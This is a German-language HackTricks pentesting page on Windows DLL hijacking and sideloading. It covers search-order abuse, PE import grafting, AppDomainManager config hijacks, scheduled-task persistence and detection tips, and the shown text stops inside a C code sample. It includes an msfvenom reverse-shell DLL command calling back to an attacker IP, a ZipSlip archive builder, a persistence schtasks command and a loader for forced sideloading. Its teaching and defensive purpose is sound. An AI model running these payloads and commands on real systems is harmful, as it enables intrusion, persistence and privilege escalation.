# DLL-Hijacking

{{#include ../../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="basic-information"></span>Grundlegende Informationen

Beim DLL-Hijacking wird eine vertrauenswürdige Anwendung dazu gebracht, eine bösartige DLL zu laden. Der Begriff umfasst mehrere Vorgehensweisen wie **DLL-Spoofing, DLL-Injection und DLL-Side-Loading**. Es wird hauptsächlich zur Codeausführung und zum Erreichen von Persistenz eingesetzt, seltener zur Privilegieneskalation. Obwohl hier die Eskalation im Mittelpunkt steht, bleibt die Hijacking-Methode unabhängig vom jeweiligen Ziel gleich.

### <span class="translation-source-anchor" id="common-techniques"></span>Gängige Techniken

Für DLL-Hijacking werden verschiedene Methoden eingesetzt, deren Wirksamkeit jeweils davon abhängt, wie die Anwendung DLLs lädt:<sup>[[4]](#references)</sup>

1. **DLL-Austausch**: Eine echte DLL wird durch eine bösartige ersetzt. Optional kann DLL-Proxying eingesetzt werden, um die Funktionalität der ursprünglichen DLL zu erhalten.
2. **Hijacking der DLL-Suchreihenfolge**: Die bösartige DLL wird in einem Suchpfad vor der legitimen DLL platziert, wodurch das Suchmuster der Anwendung ausgenutzt wird.
3. **Phantom-DLL-Hijacking**: Eine bösartige DLL wird erstellt, damit eine Anwendung sie lädt, weil sie sie für eine benötigte, aber nicht vorhandene DLL hält.
4. **DLL-Umleitung**: Suchparameter wie `%PATH%` oder `.exe.manifest`- / `.exe.local`-Dateien werden geändert, um die Anwendung zur bösartigen DLL zu leiten.
5. **WinSxS-DLL-Austausch**: Die legitime DLL wird im WinSxS-Verzeichnis durch eine bösartige Entsprechung ersetzt. Diese Methode wird häufig mit DLL-Side-Loading in Verbindung gebracht.
6. **DLL-Hijacking über relative Pfade**: Die bösartige DLL wird zusammen mit der kopierten Anwendung in einem vom Benutzer kontrollierten Verzeichnis platziert, ähnlich wie bei Binary-Proxy-Execution-Techniken.

Eine Anwendung kann auch einen **eigenen DLL-Loader** implementieren. Ein privilegierter Prozess kann ein Unterverzeichnis wie `Libraries` oder `Plugins` durchsuchen und eine ausgewählte DLL an eine Hilfskomponente übergeben, unabhängig von der normalen Windows-DLL-Suchreihenfolge. Wenn ein anderes Konto Dateien in genau diesem Verzeichnis erstellen kann, sollte dies als Ansatzpunkt für eine Überprüfung betrachtet werden: Überprüfe die Prozessidentität, die effektive ACL des Verzeichnisses, die Regel zur Dateiauswahl und einen erreichbaren Ladevorgang. Ein beschreibbares Verzeichnis neben einer ausführbaren Datei belegt nicht, dass der Prozess DLLs daraus lädt.

{{#ref}}
windows-cpython-build-landmark-sys-path-hijacking.md
{{#endref}}

### <span class="translation-source-anchor" id="post-installation-pe-import-grafting"></span>Nachträgliches Hinzufügen von PE-Importen

Beim klassischen Side-Loading bleibt die vertrauenswürdige PE-Datei unverändert; ausgenutzt wird die Auflösung des DLL-Namens. Beim **Import Grafting** wird stattdessen eine PE-Datei verändert, die bereits vom vertrauenswürdigen Programm geladen wird. Der Angreifer fügt einen Importdeskriptor und zugehörige Lookup-/IAT-Einträge für eine von ihm kontrollierte DLL hinzu. Wenn Windows diese Abhängigkeit rekursiv auflöst, lädt es die hinzugefügte DLL in den Speicher und führt ihren Initialisierungscode innerhalb des ansonsten legitimen Prozesses aus. Dabei handelt es sich um eine Änderung der PE-Datei auf dem Datenträger, nicht um denselben Vorgang wie das Ersetzen eines Funktionszeigers in der IAT eines laufenden Prozesses durch einen Runtime-Hook.<sup>[[31]](#references)[[32]](#references)</sup>

Die veränderte PE-Datei kann eine zwischengeschaltete Anbieter-DLL sein und muss nicht die ausführbare Datei sein, die vom Benutzer oder vom Task Scheduler gestartet wird. Eine wiederverwendbare Abfolge ist:<sup>[[32]](#references)</sup>

1. Die legitime ausführbare Datei und ihre Abhängigkeiten in ein vom Angreifer kontrolliertes Verzeichnis kopieren.
2. Die Importstrukturen einer Abhängigkeit so verändern, dass sie auf die bösartige DLL verweisen, während die erwarteten Exporte und das normale Verhalten der Abhängigkeit erhalten bleiben.
3. Einen Autostart-Eintrag oder eine geplante Aufgabe so konfigurieren, dass die legitime ausführbare Datei gestartet wird. Der Loader lädt die veränderte Abhängigkeit und anschließend die neu importierte DLL in den Speicher. Informationen zum Auflisten von Aufgaben findest du unter [Privilegieneskalation mit Autostart-Binärdateien](../privilege-escalation-with-autorun-binaries.md#scheduled-tasks).
4. Aufwendige Arbeiten aus `DllMain` heraushalten; der beobachtete Loader erstellte einen Worker-Thread und setzte dort die schrittweise Entschlüsselung fort.

Dies unterscheidet sich von einer Supply-Chain-Kompromittierung beim Anbieter, wenn das Anbieterpaket unverändert ist und die Importänderung erst nach der Installation erfolgt. Untersuche jedes Modul im Staging-Verzeichnis, nicht nur die Host-EXE: Vergleiche die Importlisten und Hashes der Abhängigkeiten mit einer bekanntermaßen unveränderten Installation, überprüfe Signaturen und untersuche Anbieter-Binärdateien, die von unerwarteten beschreibbaren Speicherorten wie `C:\ProgramData` aus gestartet werden. Eine geplante Aufgabe, die auf einen kopierten Crash-Reporter oder Updater in einem solchen Verzeichnis verweist, ist ein besonders nützlicher Ansatzpunkt für weitere Untersuchungen.<sup>[[32]](#references)</sup>


### <span class="translation-source-anchor" id="appdomainmanager-hijacking-execonfig--attacker-assembly"></span>AppDomainManager-Hijacking (`<exe>.config` + Angreifer-Assembly)

Klassisches DLL-Side-Loading ist nicht die einzige Möglichkeit, einen vertrauenswürdigen **.NET-Framework**-Prozess dazu zu bringen, Code eines Angreifers zu laden. Wenn die ausführbare Zieldatei eine **Managed**-Anwendung ist, berücksichtigt die CLR auch eine nach der ausführbaren Datei benannte **Anwendungskonfigurationsdatei** (zum Beispiel `Setup.exe.config`). In dieser Datei kann ein benutzerdefinierter **AppDomainManager** festgelegt werden. Wenn die Konfiguration auf eine vom Angreifer kontrollierte Assembly neben der EXE verweist, lädt die CLR diese **vor dem normalen Codepfad der Anwendung**, und sie wird innerhalb des vertrauenswürdigen Prozesses ausgeführt.<sup>[[24]](#references)</sup>

Gemäß dem Konfigurationsschema von Microsoft für .NET Framework müssen sowohl `<appDomainManagerAssembly>` als auch `<appDomainManagerType>` vorhanden sein, damit der benutzerdefinierte Manager verwendet wird.<sup>[[16]](#references)[[17]](#references)</sup>

Minimale Konfiguration:

```xml
<configuration>
  <runtime>
    <appDomainManagerAssembly value="EvilMgr, Version=1.0.0.0, Culture=neutral, PublicKeyToken=null" />
    <appDomainManagerType value="EvilMgr.Loader" />
  </runtime>
</configuration>
```

Minimaler Manager:

```csharp
using System; using System.Runtime.InteropServices;
public sealed class Loader : AppDomainManager {
  [DllImport("user32.dll")] static extern int MessageBox(IntPtr h, string t, string c, int m);
  public override void InitializeNewDomain(AppDomainSetup appDomainInfo) {
    MessageBox(IntPtr.Zero, "Loaded inside trusted .NET host", "AppDomain hijack", 0);
  }
}
```

Praktische Hinweise:
- Diese Vorgehensweise ist **spezifisch für .NET Framework**. Sie beruht auf der Verarbeitung der CLR-Konfiguration, nicht auf der Suchreihenfolge für Win32-DLLs.
- Der Host muss tatsächlich eine **verwaltete EXE** sein. Für eine schnelle Prüfung eignen sich `sigcheck -m target.exe`, `corflags target.exe` oder ein Blick auf den **CLR Runtime Header** in den PE-Metadaten.
- Der Name der Konfigurationsdatei muss exakt zum Namen der ausführbaren Datei passen (`<binary>.config`), und die Datei liegt üblicherweise **direkt neben der EXE**.
- Dies ist bei **signierten Binärdateien von Microsoft oder anderen Anbietern** nützlich, weil die vertrauenswürdige EXE unverändert bleibt, während die bösartige verwaltete Assembly im selben Prozess ausgeführt wird.
- Wenn bereits Schreibzugriff auf ein Installer- oder Update-Verzeichnis besteht, kann AppDomainManager-Hijacking als **erste Stufe** dienen, gefolgt von klassischem DLL-Sideloading oder reflektivem Laden in späteren Stufen.

### <span class="translation-source-anchor" id="signed-appdomainmanager-type-as-a-configuration-file-gadget"></span>Signierter AppDomainManager-Typ als Gadget für eine Konfigurationsdatei

Beim oben beschriebenen üblichen AppDomainManager-Konfigurations-Hijack verweist die Konfiguration auf eine Assembly des Angreifers. Ein anderer Weg unter .NET Framework nutzt eine **signierte Assembly**, die neben dem Host bereitgestellt wird oder anderweitig aufgelöst werden kann und deren Manager-Typ vom Angreifer kontrollierte Daten aus Begleitdateien liest. Der Angreifer benötigt weiterhin Kontrolle über die neben dem verwalteten Host liegende `.exe.config` und die zusätzlichen Dateien; eine Signatur der ausgewählten Assembly macht deren Konfigurationseingaben nicht sicher. Der Konfigurationsmechanismus ist etabliertes AppDomainManager-Verhalten, während die Verkettung mit einem signierten Typ in der NetamLoader-Analyse beobachtet wurde.<sup>[[16]](#references)[[17]](#references)[[35]](#references)</sup>

In dieser Kette wählt die Konfiguration `Microsoft.ApplicationServer.Caching.DataCacheFactoryConfiguration` aus `Microsoft.HostIntegration.Connectors` aus. Bei der Initialisierung sucht der Typ im Anwendungsverzeichnis nach `fabric.config`. Ein `customType`-Eintrag benennt `System.Resources.ResXResourceSet` und übergibt `Resources.resx` als Konstruktorargument. Dadurch wird ein Ressourcenparser erreicht, ohne dass eine vom Angreifer erstellte Manager-DLL mitgeliefert werden muss. Voraussetzung ist, dass die signierte AppFabric-bezogene Assembly und die genannten Framework-Klassen auf dem Zielsystem aufgelöst werden können; dies ist keine allgemeine Eigenschaft jeder verwalteten EXE.<sup>[[35]](#references)</sup> Ein konfigurierter AppDomainManager setzt außerdem eine Anwendung mit voller Vertrauenswürdigkeit voraus; andernfalls löst die CLR eine `TypeLoadException` aus.<sup>[[16]](#references)[[17]](#references)</sup>

```xml
<!-- in <host>.exe.config -->
<configuration>
  <runtime>
    <appDomainManagerType value="Microsoft.ApplicationServer.Caching.DataCacheFactoryConfiguration" />
    <appDomainManagerAssembly value="Microsoft.HostIntegration.Connectors, Version=1.0.0.0, Culture=neutral, PublicKeyToken=31bf3856ad364e35" />
  </runtime>
</configuration>
```

```xml
<!-- adjacent fabric.config -->
<section name="foo">
  <customType className="System.Resources.ResXResourceSet, System.Windows.Forms, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b77a5c561934e089(Resources.resx)" />
</section>
```

Der Inhalt von `Resources.resx` ist die Deserialisierungssenke, nicht bloß eine Datendatei; siehe [RESX zu BinaryFormatter und XAML](../../../pentesting-web/deserialization/basic-.net-deserialization-objectdataprovider-gadgets-expandedwrapper-and-json.net.md#resx-resource-parsing-to-binaryformatter-and-xaml). In der beschriebenen Phase leitete der XAML-Loader seinen AES-Schlüssel außerdem aus dem SHA-256-Hash der **vollständigen, in Kleinbuchstaben umgewandelten Host-Befehlszeile** ab und verwendete die ersten 16 Bytes des dekodierten Blobs als IV. Werden die Dateien mit einer anderen Befehlszeile erneut ausgeführt, scheitert die Entschlüsselung daher, bevor die nächste XAML-Datei geladen wird.<sup>[[35]](#references)</sup>

### <span class="translation-source-anchor" id="appdomainmanager-as-a-downloader--scheduled-task-bootstrap"></span>AppDomainManager als Downloader + Bootstrap für geplante Aufgaben

Ein praktisches Angriffsmuster besteht darin, die vertrauenswürdige verwaltete EXE sowohl mit einer bösartigen `*.config` als auch mit einer bösartigen AppDomainManager-DLL zu kombinieren, die lediglich als **kleiner Bootstrapper** dient:<sup>[[25]](#references)</sup>

1. Ein Benutzer startet einen signierten .NET-Installer oder -Updater von einem plausiblen Speicherort wie `%USERPROFILE%\Downloads`.
2. Die danebenliegende Konfigurationsdatei veranlasst die CLR, die Angreifer-Assembly zu laden, **bevor** die Logik der legitimen Anwendung startet.
3. Der bösartige Manager führt eine **Pfadprüfung** durch (beispielsweise fährt er nur fort, wenn die Host-EXE aus `Downloads` ausgeführt wird, und lässt die zweite Stufe nur aus `%LOCALAPPDATA%` laufen).
4. Wenn die Prüfung erfolgreich ist, lädt er die eigentliche Payload in einen vom Benutzer beschreibbaren Pfad wie `%LOCALAPPDATA%\PerfWatson2.exe` herunter und richtet mithilfe einer geplanten Aufgabe Persistenz ein.

Warum diese Variante relevant ist:
- Die signierte Host-EXE bleibt unverändert, sodass eine Triage, die nur den Hash der Hauptbinärdatei prüft, die Kompromittierung übersehen kann.
- Einfache **pfadbasierte Anti-Analyse** ist verbreitet: Wird das ZIP/EXE/DLL-Trio auf den Desktop, nach Temp oder in einen Sandbox-Pfad verschoben, kann dies die Angriffskette gezielt unterbrechen.
- Die AppDomainManager-DLL der ersten Stufe kann klein und unauffällig bleiben, während das eigentliche Implantat erst später abgerufen wird.

Minimales Beispiel für Persistenz, das bei diesem Muster häufig zu beobachten ist:

```cmd
schtasks /create /tn "GoogleUpdaterTaskSystem140.0.7272.0" /sc onlogon /tr "%LOCALAPPDATA%\PerfWatson2.exe" /rl highest /f
```

Hinweise:
- ` /rl highest` bedeutet **höchste verfügbare Berechtigungsstufe** für diesen Benutzer bzw. diese Sitzung; allein dadurch ist eine Rechteausweitung auf SYSTEM nicht garantiert.
- Diese Technik lässt sich oft besser als **Ausführung/Persistenz durch Missbrauch einer .NET-Konfiguration** einordnen denn als klassisches DLL-Hijacking über die Suchreihenfolge bei fehlenden DLLs, auch wenn Angreifer beides häufig miteinander verketten.

Erkennungsansätze:
- Signierte .NET-Programme, die aus **ZIP-Entpackverzeichnissen**, `Downloads`, `%TEMP%` oder anderen für Benutzer beschreibbaren Ordnern gestartet werden und bei denen eine `<exe>.config` **im selben Verzeichnis** liegt.
- Neue geplante Tasks, deren Aktion auf `%LOCALAPPDATA%`, `%APPDATA%` oder `Downloads` verweist und deren Namen Browser- oder Hersteller-Updater nachahmen.
- Kurzlebige verwaltete Bootstrap-Prozesse, die sofort eine weitere EXE herunterladen und anschließend `schtasks.exe` starten.
- Samples, die vorzeitig beendet werden, sofern der Pfad der ausführbaren Datei nicht einem erwarteten Verzeichnis im Benutzerprofil entspricht.

### <span class="translation-source-anchor" id="hijacking-an-existing-scheduled-task-to-relaunch-the-sideload-chain"></span>Einen vorhandenen geplanten Task kapern, um die Sideload-Kette erneut zu starten

Achten Sie bei der Suche nach Persistenz nicht nur auf das **Erstellen eines neuen Tasks**. Manche Angreifergruppen warten, bis ein legitimes Installationsprogramm einen **gewöhnlichen Updater-Task** erstellt, und **ändern dann die Task-Aktion**, sodass der vorhandene Name, der Autor und der Auslöser Verteidigern weiterhin vertraut erscheinen.

Wiederverwendbarer Ablauf:
1. Installieren bzw. starten Sie die legitime Software und ermitteln Sie den Task, den sie normalerweise erstellt.
2. Exportieren Sie das Task-XML und notieren Sie die aktuellen Werte von `<Exec><Command>` / `<Arguments>`.<sup>[[23]](#references)</sup>
3. Ersetzen Sie nur die Aktion, sodass der Task Ihre **vertrauenswürdige Host-EXE** aus einem für Benutzer beschreibbaren Staging-Verzeichnis startet, die anschließend die eigentliche Payload per Sideloading oder über eine AppDomain lädt.
4. Registrieren Sie denselben Task-Namen erneut, statt ein neues, auffälliges Persistenzartefakt zu erstellen.

```cmd
schtasks /query /tn "<TaskName>" /xml > task.xml
:: edit the <Exec><Command> and optional <Arguments> nodes
schtasks /create /tn "<TaskName>" /xml task.xml /f
```

Warum das unauffälliger ist:
- Der Aufgabenname kann weiterhin legitim aussehen (zum Beispiel wie der eines Updaters eines Herstellers).
- Der **Task-Scheduler-Dienst** startet die Aufgabe, sodass bei der Prüfung von übergeordneten Prozessen und Vorfahren häufig die erwartete Aufgabenplanungskette statt `explorer.exe` zu sehen ist.
- DFIR-Teams, die nur nach **neuen Aufgabennamen** suchen, könnten eine Aufgabe übersehen, deren Registrierung bereits bestand, deren Aktion jetzt aber auf `%LOCALAPPDATA%`, `%APPDATA%` oder einen anderen vom Angreifer kontrollierten Pfad verweist.

Schnelle Ansatzpunkte für die Suche:
- `schtasks /query /fo LIST /v | findstr /i "TaskName Task To Run"`
- `Get-ScheduledTask | % { [pscustomobject]@{TaskName=$_.TaskName; TaskPath=$_.TaskPath; Exec=($_.Actions | % Execute)} }`
- Vergleichen Sie die XML-Dateien unter `C:\Windows\System32\Tasks\*` und die Metadaten unter `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Schedule\TaskCache\Tree\*` mit einem Referenzstand.
- Lösen Sie einen Alarm aus, wenn eine **wie ein Hersteller-Updater aussehende Aufgabe** aus **für Benutzer beschreibbaren Verzeichnissen** ausgeführt wird oder eine .NET-EXE mit einer `*.config`-Datei im selben Verzeichnis startet.

> [!TIP]
> Eine Schritt-für-Schritt-Angriffskette, die HTML-Staging, AES-CTR-Konfigurationen und .NET-Implantate mit DLL-Sideloading kombiniert, finden Sie im folgenden Ablauf.

{{#ref}}
advanced-html-staged-dll-sideloading.md
{{#endref}}

### <span class="translation-source-anchor" id="binding-a-side-loaded-stage-to-the-service-command-line"></span>Eine per Sideloading geladene Stufe an die Dienst-Befehlszeile binden

Eine per Sideloading geladene DLL kann mehr als die erwartete Host-EXE und den erwarteten DLL-Namen voraussetzen. Mandiant beschrieb einen Loader, der die Entschlüsselung der Payload an ein Befehlszeilenargument und den Namen der ausführbaren Hostdatei bindet.<sup>[[33]](#references)</sup> In einer späteren, dienstgestützten Angriffskette lud ein kopierter legitimer Host eine benachbarte `mscoree.dll`, die `LockClrVersion` exportierte und ihre eingebettete Stufe erst entschlüsselte, nachdem sie aus dem Dienstargument und dem Basisnamen der ausführbaren Hostdatei einen AES-128-Schlüssel abgeleitet hatte. Jede Eingabe wurde auf 16 Byte gekürzt oder mit NUL-Bytes aufgefüllt; der byteweise Schlüssel war `argument XOR embedded_key XOR executable_basename`. Anschließend wurde die Payload mit AES-CBC ohne Padding entschlüsselt. Wird der Host umbenannt oder ohne das erwartete Argument gestartet, ändert sich der Schlüssel und diese Stufe kann nicht entschlüsselt werden, selbst wenn die DLL weiterhin geladen wird. Behalten Sie bei der Reproduktion oder Analyse dieser Variante das genaue Befehlszeilenargument und den Basisnamen bei.<sup>[[34]](#references)</sup>

Dies ist eine **Payload-Sperre zusätzlich zum gewöhnlichen DLL-Sideloading**, keine neue Regel für die DLL-Suchreihenfolge und für sich genommen auch keine Technik zur Rechteausweitung. Der Sicherheitskontext des Dienstes bestimmt die resultierende Berechtigungsstufe. Der [C2-Ablauf über GitHub-Issues und Repository-Dateien](../../../generic-methodologies-and-resources/github-issues-and-repository-files-c2.md) dokumentiert den späteren Transport gesondert.<sup>[[34]](#references)</sup>

## <span class="translation-source-anchor" id="finding-missing-dlls"></span>Fehlende DLLs finden

Die gängigste Methode, fehlende DLLs in einem System zu finden, besteht darin, [procmon](https://docs.microsoft.com/en-us/sysinternals/downloads/procmon) von Sysinternals auszuführen und **die** **folgenden 2 Filter einzustellen**:

![Gängige Techniken – Fehlende DLLs finden: Die gängigste Methode, fehlende DLLs in einem System zu finden, besteht darin, procmon von Sysinternals auszuführen und die folgenden 2 Filter einzustellen](<../../../images/image (961).png>)

![Gängige Techniken – Fehlende DLLs finden: Die gängigste Methode, fehlende DLLs in einem System zu finden, besteht darin, procmon von Sysinternals auszuführen und die folgenden 2 Filter einzustellen](<../../../images/image (230).png>)

und nur die **Dateisystemaktivität** anzeigen zu lassen:

![Gängige Techniken – Fehlende DLLs finden: nur die Dateisystemaktivität anzeigen lassen](<../../../images/image (153).png>)

Wenn Sie **allgemein nach fehlenden DLLs** suchen, **lassen** Sie dies einige **Sekunden** laufen.\
Wenn Sie nach einer **fehlenden DLL in einer bestimmten ausführbaren Datei** suchen, setzen Sie einen weiteren Filter, etwa **"Process Name" "contains" `<exec name>`**, führen Sie die Datei aus und beenden Sie die Ereignisaufzeichnung.<sup>[[9]](#references)</sup>

## <span class="translation-source-anchor" id="exploiting-missing-dlls"></span>Fehlende DLLs ausnutzen

Suchen Sie zur Rechteausweitung nach einer **DLL, die ein privilegierter Prozess zu laden versucht**, und zwar von einem Speicherort, an dem Sie schreiben können. Das kann geschehen, wenn Sie ein Verzeichnis kontrollieren, das vor dem Verzeichnis mit der legitimen DLL durchsucht wird, oder wenn die angeforderte DLL nicht vorhanden ist und Sie in eines der durchsuchten Verzeichnisse schreiben können.

### <span class="translation-source-anchor" id="dll-search-order"></span>DLL-Suchreihenfolge

**In der** [**Microsoft-Dokumentation**](https://docs.microsoft.com/en-us/windows/win32/dlls/dynamic-link-library-search-order#factors-that-affect-searching) **finden Sie genau beschrieben, wie die DLLs geladen werden.**

**Windows-Anwendungen** suchen nach DLLs anhand einer Reihe **vordefinierter Suchpfade** in einer bestimmten Reihenfolge. DLL-Hijacking wird möglich, wenn eine schädliche DLL gezielt in einem dieser Verzeichnisse platziert wird, sodass sie vor der echten DLL geladen wird. Eine Möglichkeit, dies zu verhindern, besteht darin, sicherzustellen, dass die Anwendung für benötigte DLLs absolute Pfade verwendet.

Unten sehen Sie die **DLL-Suchreihenfolge auf 32-Bit**-Systemen:

1. Das Verzeichnis, aus dem die Anwendung geladen wurde.
2. Das Systemverzeichnis. Verwenden Sie die Funktion [**GetSystemDirectory**](https://docs.microsoft.com/en-us/windows/desktop/api/sysinfoapi/nf-sysinfoapi-getsystemdirectorya), um den Pfad dieses Verzeichnisses zu ermitteln.(_C:\Windows\System32_)
3. Das 16-Bit-Systemverzeichnis. Es gibt keine Funktion, die den Pfad dieses Verzeichnisses ermittelt, aber es wird durchsucht. (_C:\Windows\System_)
4. Das Windows-Verzeichnis. Verwenden Sie die Funktion [**GetWindowsDirectory**](https://docs.microsoft.com/en-us/windows/desktop/api/sysinfoapi/nf-sysinfoapi-getwindowsdirectorya), um den Pfad dieses Verzeichnisses zu ermitteln.
   1. (_C:\Windows_)
5. Das aktuelle Verzeichnis.
6. Die Verzeichnisse, die in der Umgebungsvariablen PATH aufgeführt sind. Beachten Sie, dass der anwendungsspezifische Pfad, der über den Registrierungsschlüssel **App Paths** festgelegt wird, nicht dazugehört. Der Schlüssel **App Paths** wird bei der Berechnung des DLL-Suchpfads nicht verwendet.

Das ist die **standardmäßige** Suchreihenfolge bei aktiviertem **SafeDllSearchMode**. Ist er deaktiviert, rückt das aktuelle Verzeichnis an die zweite Stelle. Um diese Funktion zu deaktivieren, erstellen Sie den Registrierungswert **HKEY_LOCAL_MACHINE\System\CurrentControlSet\Control\Session Manager**\\**SafeDllSearchMode** und setzen ihn auf 0 (standardmäßig ist die Funktion aktiviert).

Wenn die Funktion [**LoadLibraryEx**](https://docs.microsoft.com/en-us/windows/desktop/api/LibLoaderAPI/nf-libloaderapi-loadlibraryexa) mit **LOAD_WITH_ALTERED_SEARCH_PATH** aufgerufen wird, beginnt die Suche im Verzeichnis des ausführbaren Moduls, das **LoadLibraryEx** lädt.

Schließlich kann eine DLL über einen absoluten Pfad statt über ihren Namen geladen werden. In diesem Fall sucht Windows nur an diesem Pfad nach der DLL selbst; anhand ihres Namens angeforderte Abhängigkeiten folgen weiterhin der jeweils geltenden Suchreihenfolge.

Es gibt weitere Möglichkeiten, die Suchreihenfolge zu ändern, die ich hier jedoch nicht erläutere.

### <span class="translation-source-anchor" id="chaining-an-arbitrary-file-write-into-a-missing-dll-hijack"></span>Einen beliebigen Dateischreibzugriff mit dem Hijacking einer fehlenden DLL verknüpfen

**Verwandte Technik:** [Oplock-gesteuerter Wechsel eines Bereitstellungspunkts bei privilegierter Fehlerbehebung](../kernel-race-condition-object-manager-slowdown.md#applied-chain-oplock-gated-mount-point-switch-against-privileged-remediation).

1. Verwenden Sie **ProcMon**-Filter (`Process Name` = Ziel-EXE, `Path` endet auf `.dll`, `Result` = `NAME NOT FOUND`), um die Namen von DLLs zu erfassen, nach denen der Prozess sucht, die er aber nicht finden kann.<sup>[[14]](#references)</sup>
2. Wenn die Binärdatei **zeitgesteuert oder als Dienst** ausgeführt wird, wird eine DLL mit einem dieser Namen, die im **Anwendungsverzeichnis** (Suchreihenfolgeeintrag Nr. 1) abgelegt wurde, bei der nächsten Ausführung geladen. In einem Fall mit einem .NET-Scanner suchte der Prozess in `C:\samples\app\` nach `hostfxr.dll`, bevor er die echte Kopie aus `C:\Program Files\dotnet\fxr\...` lud.
3. Erstellen Sie eine Payload-DLL (z. B. eine Reverse Shell) mit einem beliebigen Export: `msfvenom -p windows/x64/shell_reverse_tcp LHOST=<attacker_ip> LPORT=443 -f dll -o hostfxr.dll`.
4. Wenn Ihre Zugriffsmöglichkeit ein **beliebiger Schreibzugriff nach dem ZipSlip-Prinzip** ist, erstellen Sie ein ZIP-Archiv mit einem Eintrag, der das Entpackverzeichnis verlässt, sodass die DLL im Anwendungsordner landet:

```python
import zipfile
with zipfile.ZipFile("slip-shell.zip", "w") as z:
    z.writestr("../app/hostfxr.dll", open("hostfxr.dll","rb").read())
```

5. Liefern Sie das Archiv an den überwachten Posteingang oder die überwachte Freigabe; wenn die geplante Aufgabe den Prozess erneut startet, lädt er die bösartige DLL und führt Ihren Code unter dem Dienstkonto aus.

### <span class="translation-source-anchor" id="configuration-driven-placement-into-a-dll-side-load-directory"></span>Konfigurationsgesteuerte Platzierung in einem Verzeichnis für DLL-Sideloading

Eine aus der Ferne abgerufene **Asset-Konfiguration**, nicht nur ein Update-Manifest für ausführbare Dateien, kann bestimmen, wo ein Client heruntergeladene Dateien speichert. In betroffenen Windows-Versionen von Sogou Input Method vor 16.10 rief `SGTool.exe --appid=scdreg -update` die Konfiguration für Symbole markenspezifischer Wörterbücher über HTTP ab. Die Antwort verwendete AES-256-CBC mit einem Schlüssel und einem IV, die in `SGTool.exe` eingebettet waren; die Verschlüsselung authentifizierte den Server daher nicht. Ein Angreifer, der die DNS-Auflösung oder die HTTP-Antwort kontrollierte, konnte eine verschlüsselte Ersatzkonfiguration bereitstellen. Deren Download-URLs, die zugehörigen `md5`-Werte und die `icon`-Zielfelder konnten gemeinsam geändert werden; die Prüfsumme validierte die vom Angreifer ausgewählten Dateien, nicht deren Herkunft vom Hersteller.<sup>[[36]](#references)</sup>

Verfolgen Sie die Kette **Konfigurationsfeld → gespeicherte Datei → Auslöser der Ausführung**. In diesem Fall speicherten die gefälschten Symboleinträge eine signierte ausführbare Datei als `\SogouInput\Components\SogouComMgr.exe` und eine DLL als `\SogouInput\Components\libcef.dll`. Eine spätere Installation oder ein späteres Laden einer Komponente startete den ausgetauschten Manager, der die benachbarte DLL lud. Alternativ konnte der legitime Manager bei der Verarbeitung von `-invoke BizCenterComBundle BizCenterCom` die bereitgestellte ausführbare Hilfsdatei aus einem versionierten Verzeichnis `\Components\biz_center\<version_number>\` starten; die Hilfsdatei lud dann die benachbarte DLL per Sideloading. Diese Wege können nicht gleichzeitig genutzt werden: Der erste ersetzt den Manager, den der zweite benötigt. Beide können die Anwendung beeinträchtigen, und eine neue Komponentenversion kann das bereitgestellte versionierte Verzeichnis umgehen. Die Ausführung erfolgt im Kontext der Komponente, nicht zwangsläufig mit erhöhten Rechten. Zur damit zusammenhängenden Vertrauensgrenze bei nicht authentifizierten Metadaten und Prüfsummen siehe [Hijacking von Auto-Updatern](../abusing-auto-updaters-and-ipc.md#2-hijacking-the-update-channel-to-run-code-as-system).<sup>[[36]](#references)</sup>

### <span class="translation-source-anchor" id="forcing-sideloading-via-rtl_user_process_parametersdllpath"></span>Sideloading über RTL_USER_PROCESS_PARAMETERS.DllPath erzwingen

Eine fortgeschrittene Möglichkeit, den DLL-Suchpfad eines neu erstellten Prozesses gezielt zu beeinflussen, besteht darin, beim Erstellen des Prozesses mit den nativen APIs von ntdll das Feld DllPath in RTL_USER_PROCESS_PARAMETERS zu setzen. Wird hier ein vom Angreifer kontrolliertes Verzeichnis angegeben, kann ein Zielprozess, der eine importierte DLL anhand ihres Namens auflöst (ohne absoluten Pfad und ohne die sicheren Ladeflags), gezwungen werden, eine bösartige DLL aus diesem Verzeichnis zu laden.

Grundidee
- Erstellen Sie die Prozessparameter mit RtlCreateProcessParametersEx und geben Sie einen benutzerdefinierten DllPath an, der auf Ihren kontrollierten Ordner verweist (z. B. auf das Verzeichnis, in dem sich Ihr Dropper/Unpacker befindet).
- Erstellen Sie den Prozess mit RtlCreateUserProcess. Wenn die Zielbinärdatei eine DLL anhand ihres Namens auflöst, berücksichtigt der Loader bei der Auflösung diesen angegebenen DllPath. Dadurch wird zuverlässiges Sideloading möglich, selbst wenn die bösartige DLL nicht im selben Verzeichnis wie die Ziel-EXE liegt.

Hinweise/Einschränkungen
- Dies betrifft den erstellten Kindprozess; es unterscheidet sich von SetDllDirectory, das nur den aktuellen Prozess betrifft.
- Das Ziel muss eine DLL anhand ihres Namens importieren oder mit LoadLibrary laden (ohne absoluten Pfad und ohne Verwendung von LOAD_LIBRARY_SEARCH_SYSTEM32/SetDefaultDllDirectories).
- KnownDLLs und fest codierte absolute Pfade lassen sich nicht per Hijacking umleiten. Weitergeleitete Exporte und SxS können die Suchreihenfolge verändern.

Minimales C-Beispiel (ntdll, Wide-Strings, vereinfachte Fehlerbehandlung):

<details>
<summary>Vollständiges C-Beispiel: DLL-Sideloading über RTL_USER_PROCESS_PARAMETERS.DllPath erzwingen</summary>

```c
#include <windows.h>
#include <winternl.h>
#pragma comment(lib, "ntdll.lib")

// Prototype (not in winternl.h in older SDKs)
typedef NTSTATUS (NTAPI *RtlCreateProcessParametersEx_t)(
    PRTL_USER_PROCESS_PARAMETERS *pProcessParameters,
    PUNICODE_STRING ImagePathName,
    PUNICODE_STRING DllPath,
    PUNICODE_STRING CurrentDirectory,
    PUNICODE_STRING CommandLine,
    PVOID Environment,
    PUNICODE_STRING WindowTitle,
    PUNICODE_STRING DesktopInfo,
    PUNICODE_STRING ShellInfo,
    PUNICODE_STRING RuntimeData,
    ULONG Flags
);

typedef NTSTATUS (NTAPI *RtlCreateUserProcess_t)(
    PUNICODE_STRING NtImagePathName,
    ULONG Attributes,
    PRTL_USER_PROCESS_PARAMETERS ProcessParameters,
    PSECURITY_DESCRIPTOR ProcessSecurityDescriptor,
    PSECURITY_DESCRIPTOR ThreadSecurityDescriptor,
    HANDLE ParentProcess,
    BOOLEAN InheritHandles,
    HANDLE DebugPort,
    HANDLE ExceptionPort,
